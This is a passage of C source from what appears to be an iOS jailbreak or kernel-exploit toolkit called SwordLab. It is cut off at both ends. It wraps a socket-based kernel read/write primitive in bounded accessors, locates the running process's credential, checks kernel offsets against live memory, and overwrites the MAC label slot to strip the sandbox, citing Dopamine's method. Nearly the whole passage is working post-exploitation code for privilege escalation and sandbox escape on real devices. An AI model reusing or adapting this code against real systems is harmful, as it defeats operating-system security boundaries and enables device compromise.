    if (!report || report_size == 0) {
        return;
    }
    size_t used = strlen(report);
    if (used >= report_size - 1) {
        return;
    }
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(report + used, report_size - used, fmt, ap);
    va_end(ap);
}

static uint32_t read_le32(const uint8_t *p)
{
    uint32_t value;
    memcpy(&value, p, sizeof(value));
    return value;
}

static uint64_t read_le64(const uint8_t *p)
{
    uint64_t v = 0;
    memcpy(&v, p, sizeof(v));
    return v;
}

static int is_kernel_pointer(uint64_t value)
{
    return (value & 0xffff000000000000ULL) == 0xffff000000000000ULL;
}

void sword_support_set_krw_socket(uint64_t socket_kaddr)
{
    sword_support_set_krw_socket_pair(socket_kaddr, 0);
}

void sword_support_set_krw_socket_pair(uint64_t socket_kaddr, uint64_t pcb_kaddr)
{
    // The exploit only ever publishes the socket whose inpcb holds the icmp6
    // filter pointer it planted itself, so a published pair is by construction a
    // socket belonging to this process. Recorded because so_last_pid cannot carry
    // that proof (see the ownership block in locate_self_credential).
    if (socket_kaddr && pcb_kaddr) {
        g_krw_socket_published = 1;
    }
    if (g_krw_socket_kaddr != socket_kaddr || g_krw_pcb_kaddr != pcb_kaddr) {
        g_krw_socket_kaddr = socket_kaddr;
        g_krw_pcb_kaddr = pcb_kaddr;
        g_proc_svuid_written = 0;
        g_proc_svgid_written = 0;
        g_csflags_backup_valid = 0;
        g_self_ucred = 0;
        g_self_label = 0;
        g_label_owner = 0;
        g_label_owner_size = 0;
        g_label_extent = 0;
        g_label_embedded = 0;
        g_label_proven = 0;
        g_socket_is_self = 0;
        g_label_slot_used = -1;
        g_cred_obj_span = UCRED_SIZE;
        g_self_proc = 0;
        g_self_proc_ro = 0;
        g_have_post_backup = 0;
        g_post_unsandboxed = 0;
        g_offsets_resolved = 0;
        g_offsets_validated = 0;
        memset(&g_runtime, 0, sizeof(g_runtime));
        g_offsets_report[0] = '\0';
    }
}

void sword_support_set_ppl_bypass_ready(int ready)
{
    g_ppl_bypass_ready = !!ready;
}

// ---------------------------------------------------------------------------
// Transport-bounded accessors
//
// The socket primitive reads and writes in 32-byte units. These wrappers keep
// every unit inside the object the caller owns.
// ---------------------------------------------------------------------------

#define TRANSPORT_WINDOW 0x20

#define SWORDLAB_PROBE_SWITCH_FILE \
    "/var/mobile/Documents/swordlab-probe.cfg"

typedef struct {
    uint64_t start;
    size_t length;
} transport_window_t;

static void compute_window(uint64_t at, uint64_t obj_base, size_t obj_size,
                           transport_window_t *out)
{
    uint64_t obj_end = obj_base + obj_size;
    if (obj_size <= TRANSPORT_WINDOW) {
        out->start = obj_base;
        out->length = obj_size;
        return;
    }
    uint64_t win_end = at + TRANSPORT_WINDOW;
    if (win_end > obj_end) {
        win_end = obj_end;
    }
    uint64_t win_start = win_end - TRANSPORT_WINDOW;
    if (win_start < obj_base) {
        win_start = obj_base;
    }
    out->start = win_start;
    out->length = (size_t)(win_end - win_start);
}

static int sword_kread_bounded(uint64_t where, void *dst, size_t size,
                               uint64_t obj_base, size_t obj_size)
{
    if (!dst || size == 0 || obj_size == 0) {
        return -1;
    }
    if (where < obj_base || where - obj_base + size > obj_size) {
        return -1;
    }

    uint8_t *out = (uint8_t *)dst;
    size_t done = 0;
    while (done < size) {
        transport_window_t w;
        compute_window(where + done, obj_base, obj_size, &w);
        if (w.start > where + done || w.length == 0) {
            return -1;
        }
        uint8_t tmp[TRANSPORT_WINDOW];
        memset(tmp, 0, sizeof(tmp));
        if (kreadbuf(w.start, tmp, w.length) != 0) {
            return -1;
        }
        size_t skip = (size_t)(where + done - w.start);
        if (skip >= w.length) {
            return -1;
        }
        size_t take = w.length - skip;
        if (take > size - done) {
            take = size - done;
        }
        memcpy(out + done, tmp + skip, take);
        done += take;
    }
    return 0;
}

// Write one transport window, reporting the error instead of aborting the action.
//
// kwritebuf() runs the same sequence but calls FAILURE() on any failed step, which
// is sword_abort() - noreturn. That means the first write to a protected page ends
// the whole elevation attempt and the report never says which of the six fields
// made it. sword_kwrite_try() returns the errno instead. iOS 15 has no icmp6
// transport, so there the aborting primitive is still the only option.
static int g_last_write_errno = 0;

/*
 * Which step of the transport rejected the last write, so that "the transport is broken" and
 * "the destination page is read-only" can be told apart from the log alone. early_kwritebuf_try
 * distinguishes them by return code: -4 means the target address could not be planted (a
 * transport problem), -3 means the plant worked and the kernel's own copy was rejected (a
 * property of the destination page). Without this every failure looks like rc=-1.
 */
static int g_last_write_stage = 0;

static int sword_kwrite_window(uint64_t start, const void *buf, size_t len)
{
    g_last_write_errno = 0;
    if (sword_support_darwin_at_least(22, 0, 0)) {
        int err = 0;
        int tr = sword_kwrite_try(start, buf, len, &err);
        if (tr == 0) {
            g_last_write_stage = 0;
            return 0;
        }
        g_last_write_stage = tr;
        g_last_write_errno = err;
        if (err != 0) {
            return -1;
        }
    }
    return kwritebuf(start, buf, len);
}

static int sword_kwrite_bounded(uint64_t where, const void *src, size_t size,
                                uint64_t obj_base, size_t obj_size)
{
    if (!src || size == 0 || obj_size == 0) {
        return -1;
    }
    if (where < obj_base || where - obj_base + size > obj_size) {
        return -1;
    }

    const uint8_t *in = (const uint8_t *)src;
    size_t done = 0;
    while (done < size) {
        transport_window_t w;
        compute_window(where + done, obj_base, obj_size, &w);
        if (w.start > where + done || w.length == 0) {
            return -1;
        }
        uint8_t tmp[TRANSPORT_WINDOW];
        memset(tmp, 0, sizeof(tmp));
        if (kreadbuf(w.start, tmp, w.length) != 0) {
            return -1;
        }
        size_t skip = (size_t)(where + done - w.start);
        if (skip >= w.length) {
            return -1;
        }
        size_t take = w.length - skip;
        if (take > size - done) {
            take = size - done;
        }
        memcpy(tmp + skip, in + done, take);
        if (sword_kwrite_window(w.start, tmp, w.length) != 0) {
            return -1;
        }
        done += take;
    }
    return 0;
}

static int sword_read32_obj(uint64_t where, uint32_t *out, uint64_t obj_base,
                            size_t obj_size)
{
    return sword_kread_bounded(where, out, sizeof(*out), obj_base, obj_size);
}

static int sword_read64_obj(uint64_t where, uint64_t *out, uint64_t obj_base,
                            size_t obj_size)
{
    return sword_kread_bounded(where, out, sizeof(*out), obj_base, obj_size);
}

static int sword_write32_obj(uint64_t where, uint32_t value, uint64_t obj_base,
                             size_t obj_size)
{
    return sword_kwrite_bounded(where, &value, sizeof(value), obj_base, obj_size);
}

static int sword_write64_obj(uint64_t where, uint64_t value, uint64_t obj_base,
                             size_t obj_size)
{
    return sword_kwrite_bounded(where, &value, sizeof(value), obj_base, obj_size);
}

// Why the window placement matters: the transport hands the kernel a 32-byte
// buffer (sizeof(struct icmp6_filter)) at the target address, and the kernel
// validates that buffer against the zone element that contains it. Both device
// panics were that check firing on a window that started at cred+0x80 and ended
// at cred+0xA0, i.e. 16 bytes past a 144-byte cred element. Anchoring the window
// at the element end ([cred+0x70, cred+0x90) for the slot at cred+0x88) is what
// makes the same field write legal.
//
// Where ml_sle[slot] sits inside a label.
static size_t mac_label_slot_offset(int slot)
{
    return (size_t)(slot + 1) * sizeof(uint64_t);
}

// A slot is only reachable when the whole 8 bytes lie inside the label storage
// that this kernel actually allocated for the credential.
static int mac_label_slot_valid(int slot)
{
    if (slot < 0 || g_label_extent == 0) {
        return 0;
    }
    return mac_label_slot_offset(slot) + sizeof(uint64_t) <= g_label_extent;
}

// Confirm the credential's zone element size without a symbol table and without
// a per-device constant. A credential on this generation of kernel embeds its
// mac_label in its own tail, so cr_label is a pointer that satisfies
//     *(cred + label_off) == cred + label_off + 8
// and the same relation holds again for the *next* element at exactly the zone
// stride. Finding the stride therefore proves both the geometry and the object
// end, and it is checked by reading memory that is guaranteed to be mapped (the
// page holding our own credential).
#ifndef SWORD_PAGE_MASK
#define SWORD_PAGE_MASK 0x3fffULL  /* 16 KB zone pages on every supported device */
#endif

// Every access through the ICMP6 transport is a full 32-byte window, and the
// kernel validates that window against the zone element containing it (that is
// what four "zone bound checks ... in zone [cred]" panics on this device have
// been: a 32-byte window planted at <cred element>+0x80, 16 bytes past the end of
// a 144-byte element). So a probe may only read spans that lie inside one element.
//
// Two such reads settle the credential layout:
//
//   A. the word at cred+0x78 - if it equals cred+0x80 the label is embedded in
//      this credential's tail, exactly as the element size implies;
//   B. the word at cred+0x108 - the same field of the element that starts at
//      cred+0x90; if it equals cred+0x110 the stride really is 0x90 and the
//      embedded pattern repeats, so 0x90 is measured, not assumed.
//
// Read A uses [cred, cred+0x90) (its last window is anchored to end at cred+0x90)
// and read B uses [cred+0x90, cred+0x120); neither can cross an element boundary.
#define CRED_ELEMENT_SIZE  0x90
#define CRED_LABEL_OFF     UCRED_OFF_LABEL

static int cred_element_probe(uint64_t cred, uint64_t *self_word,
                              uint64_t *neighbour_word)
{
    uint8_t own[CRED_ELEMENT_SIZE];
    uint8_t next[0x30];
    if (sword_kread_bounded(cred, own, sizeof(own), cred,
                            sizeof(own)) != 0) {
        return -1;
    }
    memcpy(self_word, own + CRED_LABEL_OFF, sizeof(*self_word));
    *self_word = UNSIGN_PTR(*self_word);
    if (sword_kread_bounded(cred + CRED_ELEMENT_SIZE, next, sizeof(next),
                            cred + CRED_ELEMENT_SIZE, sizeof(next)) != 0) {
        return 0;  /* the neighbour may belong to a different generation; A alone
                      still decides whether the label is embedded */
    }
    memcpy(neighbour_word, next + (CRED_ELEMENT_SIZE + CRED_LABEL_OFF) -
                              CRED_ELEMENT_SIZE, sizeof(*neighbour_word));
    *neighbour_word = UNSIGN_PTR(*neighbour_word);
    return 1;
}

// Work out the label geometry from the credential and the pointer stored in it.
// Nothing is keyed off a device model or an iOS build string: the distance from
// the credential start to its label tells the two layouts apart, and the size of
// the resulting object bounds every later write.
static void resolve_label_geometry(uint64_t cred, uint64_t label,
                                   char *report, size_t report_size)
{
    g_label_proven = 0;
    uint64_t self_word = 0, neighbour_word = 0;
    int probed = cred_element_probe(cred, &self_word, &neighbour_word);
    int embedded = probed >= 0 && self_word == cred + CRED_LABEL_OFF + sizeof(uint64_t);
    int stride_confirmed = probed == 1 &&
        neighbour_word == cred + CRED_ELEMENT_SIZE + CRED_LABEL_OFF + sizeof(uint64_t);
    g_label_embedded = embedded;
    if (embedded) {
        g_label_owner = cred;
        g_label_owner_size = CRED_ELEMENT_SIZE;
        g_label_extent = CRED_ELEMENT_SIZE - CRED_LABEL_OFF - sizeof(uint64_t);
        g_label_proven = 1;
        report_append(report, report_size,
                      "label embedded: *(cred+%#llx) == cred+%#llx%s, element %s at "
                      "%#llx, label extent %#llx -> slot 0 writable at cred+%#llx.\n",
                      (unsigned long long)CRED_LABEL_OFF,
                      (unsigned long long)(CRED_LABEL_OFF + sizeof(uint64_t)),
                      stride_confirmed ? " and the next credential repeats the pattern" : "",
                      stride_confirmed ? "size measured" : "size from the panic logs",
                      (unsigned long long)CRED_ELEMENT_SIZE,
                      (unsigned long long)g_label_extent,
                      (unsigned long long)(CRED_LABEL_OFF + 2 * sizeof(uint64_t)));
    } else {
        // The label is a separate allocation. This is not the embedded layout the
        // fixed builds assumed, and the refusal that used to live here was correct
        // for the wrong reason: the geometry is provable from the primitive's own
        // width rather than from the credential.
        //
        // Every read and write on this transport is a 32-byte access starting where
        // it is asked to start (EARLY_KRW_LENGTH is 0x20 no matter what size was
        // requested). Dopamine's non-arm64e unsandbox is, in its own words, exactly
        //     mac_label_set(kread_ptr(kern_ucred + koffsetof(ucred, label)), 0, -1);
        // (BaseBin/launchdhook/src/jbserver/jbdomain_root.c:53) and mac_label_set is
        //     kwrite64(label + (slot + 1) * sizeof(uint64_t), value);
        // (BaseBin/libjailbreak/src/kernel.c:220-229) for !host_is_arm64e(). That is
        // a kwrite64 at label+0x8, which on this transport is a 32-byte access ending
        // at label+0x28, shipping code running on real devices. A mac_label element is
        // therefore at least 0x28 bytes wide, and [label, label+0x20) cannot leave it.
        // The pointer is also 32-byte aligned in both runs measured so far
        // (0x...7f40, 0x...54e0), which is what a zone element base looks like.
        //
        // Note what this does NOT claim: that this object is a label with the slots
        // Dopamine expects at these positions. That is only settled by the write
        // landing and /var becoming readable, which clear_sandbox_label() checks and
        // reverts if it does not.
        g_label_owner = label;
        g_label_owner_size = MAC_LABEL_OBJECT_SIZE;
        g_label_extent = MAC_LABEL_OBJECT_SIZE;
        g_label_proven = 1;
        report_append(report, report_size,
                      "cr_label is at cred+%#llx and points %#llx away, so the label "
                      "is a separate object, not embedded. Registering its span as "
                      "[%#llx, %#llx): width justified by the transport itself, since "
                      "Dopamine's arm64 unsandbox is kwrite64 at label+0x8, which on "
                      "this primitive is a 32-byte access ending at label+0x28.\n",
                      (unsigned long long)CRED_LABEL_OFF,
                      (unsigned long long)(label - cred),
                      (unsigned long long)label,
                      (unsigned long long)(label + MAC_LABEL_OBJECT_SIZE));
    }
    g_cred_obj_span = g_label_embedded ? g_label_owner_size : UCRED_SIZE;
    (void)stride_confirmed;
    g_label_slot_used = -1;
    report_append(report, report_size,
                  "label %#llx is %s the credential (%#llx, +%#llx): object "
                  "end %#llx (%lu bytes), %d writable slot(s).\n",
                  (unsigned long long)label,
                  g_label_embedded ? "embedded at the tail of" : "a separate object from",
                  (unsigned long long)cred,
                  (unsigned long long)(label - cred),
                  (unsigned long long)(g_label_owner + g_label_owner_size),
                  (unsigned long)g_label_owner_size,
                  mac_label_slot_valid(2) ? 3 : (mac_label_slot_valid(1) ? 2 : 1));
}

// mac_label_set(), bounded version: writes 8 bytes at label + (slot + 1) * 8,
// inside the object the label belongs to. The value -1 is what removes the
// sandbox from the credential.
static int sword_mac_label_set_bounded(uint64_t label, int slot, uint64_t value)
{
    if (!mac_label_slot_valid(slot)) {
        return -1;
    }
    return sword_write64_obj(label + mac_label_slot_offset(slot), value,
                             g_label_owner, g_label_owner_size);
}

static int sword_mac_label_get_bounded(uint64_t label, int slot, uint64_t *value_out)
{
    if (!value_out || !mac_label_slot_valid(slot)) {
        return -1;
    }
    return sword_read64_obj(label + mac_label_slot_offset(slot), value_out,
                            g_label_owner, g_label_owner_size);
}

/*
 * Dopamine's 0 == -1 mapping (kernel.c mac_label_get/set) applied on top of
 * the bounded accessors. The unsandbox flow must go through these, not
 * straight to sword_mac_label_set/get in SwordKernel.c: the socket transport
 * expands every access to a 32-byte window starting at the requested address,
 * so an 8-byte write at label+8 (slot 0) covers [label+8, label+40) and
 * overflows a 0x20-byte MAC-label zone object by 8 bytes. Confirmed on
 * iPhone10,5 / iOS 16.7.16:
 *   zone bound checks: buffer 0xffffffdd44342848 of length 32 overflows
 *   object 0xffffffdd44342840 of size 32 in zone [MAC Labels]
 * compute_window() keeps each 32-byte window inside g_label_owner, so the
 * bounded route cannot spill into the neighbouring zone element.
 */
static uint64_t sword_mac_label_get_mapped(uint64_t label, int slot)
{
    uint64_t value = 0;
    if (sword_mac_label_get_bounded(label, slot, &value) != 0) {
        return 0;
    }
    if (!gSystemInfo.kernelStruct.proc_ro.exists && value == 0) {
        value = (uint64_t)-1;
    }
    return value;
}

static void sword_mac_label_set_mapped(uint64_t label, int slot, uint64_t value)
{
    if (!gSystemInfo.kernelStruct.proc_ro.exists && value == (uint64_t)-1) {
        value = 0;
    }
    sword_mac_label_set_bounded(label, slot, value);
}

// ---------------------------------------------------------------------------
// Capability report
// ---------------------------------------------------------------------------

int sword_post_get_caps(sword_post_caps_t *caps)
{
    if (!caps) {
        return -1;
    }
    memset(caps, 0, sizeof(*caps));

    // A PPL/SPTM bypass is only required for the later jailbreak stages
    // (patching executable memory, converting task ports). It is not required
    // to write this process's own ucred/proc/proc_ro/mac_label zone memory,
    // which is what Dopamine's elevatePrivileges does with plain kernel
    // writes. So a missing bypass must not disable the credential path.
    caps->ppl_required = g_target_is_arm64e == 1;
    caps->ppl_bypass_ready = g_ppl_bypass_ready;

    if (g_target_is_arm64e < 0) {
        caps->can_attempt_post_exploitation = 0;
        snprintf(caps->reason, sizeof(caps->reason),
                 "Could not determine whether the target is arm64 or arm64e "
                 "(hw.cpusubtype failed). Writes stay disabled because the "
                 "pointer-auth state is unknown.");
        return 0;
    }

    if (!gPrimitives.kreadbuf || !gPrimitives.kwritebuf) {
        caps->can_attempt_post_exploitation = 0;
        snprintf(caps->reason, sizeof(caps->reason),
                 "No kernel read/write backend is installed yet. Run the "
                 "exploit before attempting privilege elevation.");
        return 0;
    }

    caps->can_attempt_post_exploitation = 1;

    if (g_target_is_arm64e == 1) {
        snprintf(caps->reason, sizeof(caps->reason),
                 "arm64e target: ucred/proc/proc_ro/MAC-label zones are "
                 "ordinary kernel memory and are not PPL-protected, so a plain "
                 "write is the intended route; pointer auth uses "
                 "pointer_mask=%#llx. Whether THIS transport's copies are "
                 "accepted there has not been measured on an arm64e device - on "
                 "arm64 they were refused with EFAULT - and every write is "
                 "verified by readback before it is kept.",
                 (unsigned long long)kconstant(pointer_mask));
    } else {
        snprintf(caps->reason, sizeof(caps->reason),
                 "arm64 target: writes measured, not assumed. Inpcb and socket zone "
                 "stores are accepted; every write into the credential and MAC-label "
                 "zones measured so far came back EFAULT (errno 14) on both exploits, "
                 "while the kernel itself still updates those pages (cr_ref moves "
                 "between actions). So a copy-based route cannot patch a credential "
                 "here; see docs/ESCAPE_FIX.md.");
    }
    return 0;
}

// ---------------------------------------------------------------------------
// Offset resolution
// ---------------------------------------------------------------------------

static int offsets_read_fn(uint64_t address, void *buffer, size_t size,
                           void *context)
{
    (void)context;
    return kreadbuf(address, buffer, size);
}

static void fill_offset_env(sword_offset_env_t *env)
{
    memset(env, 0, sizeof(*env));

    struct utsname name;
    if (uname(&name) == 0) {
        sscanf(name.release, "%u.%u.%u", &env->darwin_major, &env->darwin_minor,
               &env->darwin_patch);
        snprintf(env->machine, sizeof(env->machine), "%s", name.machine);
    }
    env->is_arm64e = g_target_is_arm64e == 1;

    uint64_t base = 0, slide = 0;
    if (sword_get_kernel_info(&base, &slide) == 0 && base) {
        env->kernel_base = base;
    } else {
        env->kernel_base = kconstant(staticBase) + kconstant(slide);
    }

    env->rw_socket = g_krw_socket_kaddr;
    env->rw_socket_pcb = g_krw_pcb_kaddr;
    env->pid = (uint32_t)getpid();
    env->uid = (uint32_t)getuid();
    env->gid = (uint32_t)getgid();
}

static void publish_offsets(const sword_offset_set_t *set)
{
    gSystemInfo.kernelStruct.inpcb.list_next = set->inpcb_list_next;
    gSystemInfo.kernelStruct.inpcb.list_prev = set->inpcb_list_prev;
    gSystemInfo.kernelStruct.inpcb.pcbinfo = set->inpcb_pcbinfo;
    gSystemInfo.kernelStruct.inpcb.socket = set->inpcb_socket;
    gSystemInfo.kernelStruct.inpcb.icmp6filt = set->inpcb_icmp6filt;
    gSystemInfo.kernelStruct.inpcbinfo.ipi_zone = set->inpcbinfo_ipi_zone;
    gSystemInfo.kernelStruct.kalloc_type_view.kt_zv_zv_name =
        set->kalloc_type_view_kt_zv_zv_name;
    gSystemInfo.kernelStruct.socket.proto = set->socket_proto;
    gSystemInfo.kernelStruct.socket.usecount = set->socket_usecount;
    gSystemInfo.kernelStruct.protosw.input = set->protosw_input;
}

static int ucred_shape_matches(uint64_t candidate, uint32_t uid, uint32_t gid,
                               uint8_t *out, uint64_t *label_out);

// Confirm the offset table against live values, without the prober.
//
// This exists because the only thing that used to set g_offsets_validated was
// sword_offsets_probe, so disabling the prober stopped the escape before it wrote
// anything ("Offsets could not be resolved for this kernel"). Each check below is a
// value that can only appear at the offset the table claims:
//
//   so_usecount   the leak the exploit drove through this socket left 0x00001001 in
//                 the high half of the 64-bit reference count; no other socket field
//                 carries that.
//   so_cred       a pointer whose target matches all six uid/gid fields of this
//                 process - the same evidence ucred_shape_matches uses.
//   so_last_pid   the pid of the last syscall on this socket, which is us, and which
//                 also settles the ownership question the prober used to answer.
//   so_proto      a pointer into kernel data whose protosw.input lands in the
//                 kernel text range.
//
// Every read stays inside a span that is known rather than guessed: the socket scan
// span (the prober swept 0x300 bytes of it in all five panicking builds and only the
// credential chase faulted), UCRED_SIZE for the credential (the element is 0x90, from
// the panics), and page-backed static data for protosw, which is not a zone object.
static int confirm_table_offsets(char *report, size_t report_size)
{
    const uint64_t socket = g_krw_socket_kaddr;
    unsigned hits = 0;

    if (!socket) {
        return 0;
    }

    uint64_t usecount = 0;
    if (sword_read64_obj(socket + g_offsets.socket_usecount, &usecount, socket,
                         SOCKET_SCAN_SPAN) == 0 &&
        (usecount >> 32) == 0x00001001ULL) {
        hits++;
        report_append(report, report_size,
                      "confirmed socket.usecount=%#llx: leak marker %#llx present.\n",
                      (unsigned long long)g_offsets.socket_usecount,
                      (unsigned long long)usecount);
    } else {
        report_append(report, report_size,
                      "socket.usecount=%#llx unreadable or marker absent (%#llx).\n",
                      (unsigned long long)g_offsets.socket_usecount,
                      (unsigned long long)usecount);
    }

    uint64_t proto = 0;
    if (sword_read64_obj(socket + g_offsets.socket_proto, &proto, socket,
                         SOCKET_SCAN_SPAN) == 0 && is_kernel_pointer(proto)) {
        proto = UNSIGN_PTR(proto);
        uint64_t input = 0;
        if (sword_read64_obj(proto + g_offsets.protosw_input, &input, proto,
                             0x80) == 0) {
            input = UNSIGN_PTR(input);
            uint64_t kbase = 0, kslide = 0;
            if (sword_get_kernel_info(&kbase, &kslide) != 0 || !kbase) {
                kbase = g_offsets.static_base;
            }
            if (is_kernel_pointer(input) && input >= kbase &&
                input - kbase < 0x10000000ULL) {
                hits++;
                report_append(report, report_size,
                              "confirmed socket.proto=%#llx and protosw.input=%#llx "
                              "point into kernel text (%#llx).\n",
                              (unsigned long long)g_offsets.socket_proto,
                              (unsigned long long)proto,
                              (unsigned long long)input);
            }
        }
    }

    uint64_t cred = 0, label = 0;
    uint8_t cred_image[UCRED_SIZE];
    memset(cred_image, 0, sizeof(cred_image));
    if (sword_read64_obj(socket + g_offsets.socket_cred, &cred, socket,
                         SOCKET_SCAN_SPAN) == 0) {
        cred = UNSIGN_PTR(cred);
        if (ucred_shape_matches(cred, (uint32_t)getuid(), (uint32_t)getgid(),
                                cred_image, &label)) {
            hits += 2;
            report_append(report, report_size,
                          "confirmed socket.cred=%#llx: all six id fields equal "
                          "uid=%u gid=%u.\n", (unsigned long long)cred,
                          (unsigned)getuid(), (unsigned)getgid());
            uint32_t pid_at = 0;
            if (sword_read32_obj(socket + g_offsets.socket_last_pid, &pid_at,
                                 socket, SOCKET_SCAN_SPAN) == 0) {
                report_append(report, report_size,
                              "socket.cred+4 = %u, this pid = %u (%s).\n",
                              (unsigned)pid_at, (unsigned)getpid(),
                              pid_at == (uint32_t)getpid() ? "ours" : "not ours");
                if (pid_at == (uint32_t)getpid()) {
                    hits++;
                }
            }
            if (label == cred + UCRED_OFF_LABEL + sizeof(uint64_t)) {
                report_append(report, report_size,
                              "cr_label at socket-confirmed %#llx is embedded in the "
                              "credential (cred+%#llx) as the 144-byte element "
                              "predicts.\n", (unsigned long long)label,
                              (unsigned long long)(UCRED_OFF_LABEL + sizeof(uint64_t)));
            }
        }
    }

    // The marker plus the credential is the minimum worth writing on: usecount says
    // the socket really is the KRW socket the exploit built, and the id fields say
    // the credential found at the table's offset is the one carrying this process's
    // ids.
    if (hits >= 3) {
        report_append(report, report_size,
                      "table offsets confirmed by live values (%u checks).\n", hits);
        return (int)hits;
    }
    report_append(report, report_size,
                  "only %u of the table's offsets could be confirmed by value; the "
                  "writes stay disabled.\n", hits);
    return 0;
}

static int resolve_offsets(char *report, size_t report_size)
{
    if (g_offsets_resolved) {
        report_append(report, report_size, "%s", g_offsets_report);
        return g_offsets_validated ? 0 : -1;
    }

    sword_offset_env_t env;
    fill_offset_env(&env);

    char why[256] = {0};
    uint64_t static_base = 0xfffffff007004000ULL;
    if (sword_offsets_select(&env, &g_offsets, why, sizeof(why)) != 0) {
        snprintf(g_offsets_report, sizeof(g_offsets_report),
                 "The offset table has no entry for this configuration (%s).\n",
                 why);
        report_append(report, report_size, "%s", g_offsets_report);
        g_offsets_resolved = 1;
        g_offsets_validated = 0;
        return -1;
    }
    static_base = g_offsets.static_base;

    int cache_hit = 0;
    if (sword_offsets_cache_load(&env, &g_offsets, &cache_hit, why,
                                 sizeof(why)) == 0 &&
        cache_hit) {
        g_offsets.static_base = static_base;
    } else {
        sword_offsets_select(&env, &g_offsets, why, sizeof(why));
        g_offsets.static_base = static_base;
    }

    memset(g_offsets_report, 0, sizeof(g_offsets_report));
    if (cache_hit) {
        report_append(g_offsets_report, sizeof(g_offsets_report),
                      "Loaded cached offsets for %s Darwin %u.%u.%u.\n",
                      env.machine, env.darwin_major, env.darwin_minor,
                      env.darwin_patch);
    }

    // All five device panics were inside the prober, not the escape: candidate
    // sweeps dereference values that are only occasionally pointers, and each such
    // guess places a 32-byte window inside whatever zone element really holds it.
    // The version table already carries every offset Dopamine uses for this
    // generation, so probing is now opt-in (SWORDLAB_PROBE=1) and the escape runs
    // on table offsets verified field by field against live values.
    const char *probe_switch = getenv("SWORDLAB_PROBE");
    // Reachable switch: create an empty swordlab-probe.cfg in the SwordLab folder
    // shown in the Files app to ask for live offset discovery again.
    int probe_enabled = (probe_switch && probe_switch[0] != '0' &&
                         probe_switch[0] != '\0') ||
                        access(SWORDLAB_PROBE_SWITCH_FILE, F_OK) == 0;
    unsigned confirmed = 0, corrected = 0;
    if (probe_enabled && gPrimitives.kreadbuf) {
        sword_offsets_probe(&env, offsets_read_fn, NULL, &g_offsets, &g_runtime,
                            &confirmed, &corrected, g_offsets_report,
                            sizeof(g_offsets_report));
    } else {
        report_append(g_offsets_report, sizeof(g_offsets_report),
                      "Offset probing %s: table values in use. Every read the "
                      "prober makes is a 32-byte window inside a zone element, so a "
                      "wrong candidate reboots the device; that is where all five "
                      "panics came from. Set SWORDLAB_PROBE=1 to probe again.%s\n",
                      probe_enabled ? "returned no usable chain" : "disabled",
                      probe_enabled ? "" : " (this is the safe default)");
    }
    g_offsets.static_base = static_base;

    char described[512];
    sword_offsets_describe(&g_offsets, described, sizeof(described));
    report_append(g_offsets_report, sizeof(g_offsets_report),
                  "%s Darwin %u.%u.%u (%s): %s\n", env.machine,
                  env.darwin_major, env.darwin_minor, env.darwin_patch,
                  env.is_arm64e ? "arm64e" : "arm64", described);

    publish_offsets(&g_offsets);

    if (g_runtime.proc_found) {
        g_offsets_validated = 1;
        sword_offsets_cache_store(&env, &g_offsets);
    } else if (confirmed > 0) {
        // Socket-level offsets were validated even though the proc chain is
        // unavailable; credential writes can still proceed from so_cred.
        g_offsets_validated = 1;
    } else if (confirm_table_offsets(g_offsets_report,
                                     sizeof(g_offsets_report)) >= 3) {
        // No prober, but the table has just been proven field by field against
        // live memory, which is the same evidence the prober used to produce.
        g_offsets_validated = 1;
    }

    report_append(report, report_size, "%s", g_offsets_report);
    g_offsets_resolved = 1;
    return g_offsets_validated ? 0 : -1;
}

static int ucred_shape_matches(uint64_t candidate, uint32_t uid, uint32_t gid,
                               uint8_t *out, uint64_t *label_out)
{
    uint8_t cred[UCRED_SIZE];
    if (candidate < 0x20) {
        return 0;
    }
    if (sword_kread_bounded(candidate, cred, UCRED_SIZE, candidate,
                            UCRED_SIZE) != 0) {
        return 0;
    }
    // Not named cr_uid/cr_gid: <sys/ucred.h> defines cr_gid as cr_groups[0] and
    // cr_uid as a field accessor, so those identifiers are macros here.
    uint32_t seen_uid = read_le32(cred + UCRED_OFF_UID);
    uint32_t seen_ruid = read_le32(cred + UCRED_OFF_RUID);
    uint32_t seen_svuid = read_le32(cred + UCRED_OFF_SVUID);
    uint32_t seen_gid = read_le32(cred + UCRED_OFF_GROUPS);
    uint32_t seen_rgid = read_le32(cred + UCRED_OFF_RGID);
    uint32_t seen_svgid = read_le32(cred + UCRED_OFF_SVGID);
    uint64_t label = 0;
    memcpy(&label, cred + UCRED_OFF_LABEL, sizeof(label));
    label = UNSIGN_PTR(label);

    if (seen_uid != uid || seen_ruid != uid || seen_svuid != uid) {
        return 0;
    }
    if (seen_gid != gid || seen_rgid != gid || seen_svgid != gid) {
        return 0;
    }
    if (!is_kernel_pointer(label)) {
        return 0;
    }
    if (out) {
        memcpy(out, cred, UCRED_SIZE);
    }
    if (label_out) {
        *label_out = label;
    }
    return 1;
}

// Order the candidate so_cred offsets by distance from the best guess, so a
// version whose layout differs still finds its credential quickly while every
// address that is read stays inside the socket object.
static size_t order_scan_offsets(uint64_t center, int *out, size_t max)
{
    size_t n = 0;
    for (int delta = 0; delta <= 0x100 && n < max; delta += 8) {
        int lo = (int)center - delta;
        int hi = (int)center + delta;
        if (lo >= 0x100 && lo + 8 <= SOCKET_SCAN_SPAN && n < max) {
            out[n++] = lo;
        }
        if (delta != 0 && hi >= 0x100 && hi + 8 <= SOCKET_SCAN_SPAN &&
            n < max) {
            out[n++] = hi;
        }
    }
    return n;
}

// Resolve this process's ucred and MAC label, and, when the translation chain
// validated, its proc and proc_ro.
static int locate_self_credential(uint64_t *ucred_out, uint64_t *label_out,
                                  uint8_t *cred_out, char *report,
                                  size_t report_size)
{
    if (!g_krw_socket_kaddr) {
        report_append(report, report_size,
                      "No KRW socket address was published by the exploit.\n");
        return -1;
    }
    if (resolve_offsets(report, report_size) != 0) {
        report_append(report, report_size,
                      "Offsets could not be resolved for this kernel, so no "
                      "candidate address is trustworthy. No write attempted.\n");
        return -1;
    }

    uint32_t expected_uid = (uint32_t)getuid();
    uint32_t expected_gid = (uint32_t)getgid();
    uint64_t found_ucred = g_runtime.proc_found ? g_runtime.ucred : 0;
    uint64_t found_label = 0;
    uint8_t found_cred[UCRED_SIZE];
    memset(found_cred, 0, sizeof(found_cred));

    if (found_ucred &&
        !ucred_shape_matches(found_ucred, expected_uid, expected_gid, found_cred,
                             &found_label)) {
        report_append(report, report_size,
                      "The validated chain produced ucred %#llx but its shape "
                      "did not match uid=%u gid=%u; falling back to a socket "
                      "scan.\n", (unsigned long long)found_ucred, expected_uid,
                      expected_gid);
        found_ucred = 0;
    }

    if (!found_ucred) {
